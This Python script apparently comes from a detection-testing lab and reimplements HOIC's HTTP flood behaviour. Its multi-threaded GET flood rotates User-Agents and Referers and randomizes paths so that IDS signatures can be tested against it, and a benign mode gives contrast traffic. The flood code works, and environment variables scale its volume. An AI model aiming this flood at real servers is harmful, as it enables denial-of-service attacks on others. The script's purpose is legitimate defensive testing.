#!/usr/bin/env python3
"""Lab-only reimplementation of HOIC's documented booster-style HTTP flood wire behaviour.

This is NOT HOIC and runs none of its code. HOIC (High Orbit Ion Cannon) is a closed-source RealBasic
Windows GUI tool: there is no auditable or pinnable source to build from, and running an untrusted
prebuilt Windows binary would violate the lab's payload rules (references/safety.md; Docker is not a
VM boundary). This script reimplements only HOIC's documented "booster script" wire behaviour for
detection-test traffic:

  http   a multi-threaded HTTP GET flood whose booster behaviour rotates a list of User-Agent and
         Referer strings and randomizes the request URL/path across many concurrent requests. The
         HOIC signature a detector keys on is that rotation variety (many distinct User-Agents and
         paths), not raw request volume.
  benign  an ordinary single-User-Agent paced GET sequence to one path, for contrast.

Only the Python standard library is used. The generator exits 0 on success and non-zero on failure,
and NEVER falls back to another mode. Usage: hoic_reimpl.py <host> <http|benign>
"""
import itertools
import os
import random
import socket
import sys
import threading
import time

STARTUP_SECONDS = 2.0
PORT = 80

# HOIC booster scripts ship lists of User-Agents and Referers and rotate through them, randomizing
# the URL per request. These are documentation of that behaviour (detection strings), not a weapon.
# The strings are kept comma-free on purpose: tshark prints a repeated field comma-separated and the
# verify.py distinct counter splits on that comma, so a User-Agent carrying a literal comma (the
# common "(KHTML, like Gecko)") would be miscounted. Using ';' keeps each rotated value one token.
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML; like Gecko) Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML; like Gecko) Version/16.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML; like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko",
    "Opera/9.80 (Windows NT 6.0) Presto/2.12.388 Version/12.14",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.invalid/bot.html)",
    "Mozilla/5.0 (Windows NT 5.1; rv:7.0.1) Gecko/20100101 Firefox/7.0.1",
    "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 5.1; Trident/4.0)",
    "Mozilla/5.0 (Android 13; Mobile; rv:109.0) Gecko/118.0 Firefox/118.0",
    "Mozilla/5.0 (PlayStation 4 5.55) AppleWebKit/601.2 (KHTML; like Gecko)",
    "curl/8.1.2",
]
REFERERS = [
    "http://www.google.invalid/",
    "http://www.bing.invalid/",
    "http://www.yahoo.invalid/",
    "http://www.wikipedia.invalid/",
    "http://www.reddit.invalid/",
    "http://www.example.invalid/",
    "http://forum.example.invalid/thread",
    "http://news.example.invalid/latest",
]
PATH_WORDS = ["index", "home", "login", "search", "cart", "profile", "about", "news", "blog", "api"]


def _int(name, default):
    raw = os.environ.get(name)
    if raw is None:
        return default
    try:
        value = int(raw.strip())
    except (TypeError, ValueError):
        sys.exit(f"Error: {name}={raw!r} is not an integer.")
    if value < 1:
        sys.exit(f"Error: {name}={raw!r} must be >= 1.")
    return value


def http_get(host, path, user_agent, referer):
    request = (
        f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
        f"User-Agent: {user_agent}\r\nReferer: {referer}\r\nConnection: close\r\n\r\n"
    ).encode()
    try:
        with socket.create_connection((host, PORT), timeout=2.0) as sock:
            sock.settimeout(2.0)
            sock.sendall(request)
            while sock.recv(4096):
                pass
    except OSError:
        return False
    return True


def booster_flood(host):
    """Multi-threaded booster flood: each worker rotates User-Agents/Referers and randomizes paths."""
    threads_n = _int("THREADS", 10)
    per_thread = _int("REQUESTS_PER_THREAD", 16)
    pace = float(os.environ.get("PACE", "0.08"))
    counter = itertools.count()
    ok = [0]
    lock = threading.Lock()

    def worker(seed):
        rng = random.Random(seed)
        local_ok = 0
        for _ in range(per_thread):
            ua = rng.choice(USER_AGENTS)
            ref = rng.choice(REFERERS)
            word = rng.choice(PATH_WORDS)
            token = rng.randrange(10 ** 9)
            seq = next(counter)
            path = f"/{word}?r={token}&n={seq}"
            if http_get(host, path, ua, ref):
                local_ok += 1
            time.sleep(pace)
        with lock:
            ok[0] += local_ok

    workers = [threading.Thread(target=worker, args=(i,)) for i in range(threads_n)]
    for w in workers:
        w.start()
    for w in workers:
        w.join()
    total = threads_n * per_thread
    print(f"http: booster flood sent {ok[0]}/{total} GET(s) from {threads_n} worker(s), "
          f"rotating {len(USER_AGENTS)} User-Agents / {len(REFERERS)} Referers and randomized paths", flush=True)
    if ok[0] < total:
        sys.exit(f"Error: only completed {ok[0]}/{total} HOIC booster request(s).")


def benign(host):
    """Ordinary single-User-Agent paced GETs to one path, no booster rotation."""
    count = _int("BENIGN_REQUESTS", 5)
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML; like Gecko) Chrome/120.0 Safari/537.36"
    ok = 0
    for _ in range(count):
        if http_get(host, "/", ua, "http://www.example.invalid/"):
            ok += 1
        time.sleep(1.0)
    print(f"benign: sent {ok}/{count} ordinary GET(s) to {host}:{PORT}", flush=True)
    if ok < count:
        sys.exit(f"Error: only completed {ok}/{count} benign request(s).")


MODES = {"http": booster_flood, "benign": benign}


def main(argv):
    if len(argv) != 2:
        sys.exit("usage: hoic_reimpl.py <host> <http|benign>")
    host, mode = argv
    if mode not in MODES:
        sys.exit(f"Error: mode '{mode}' is not http or benign.")
    time.sleep(STARTUP_SECONDS)   # let tcpdump start
    MODES[mode](host)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
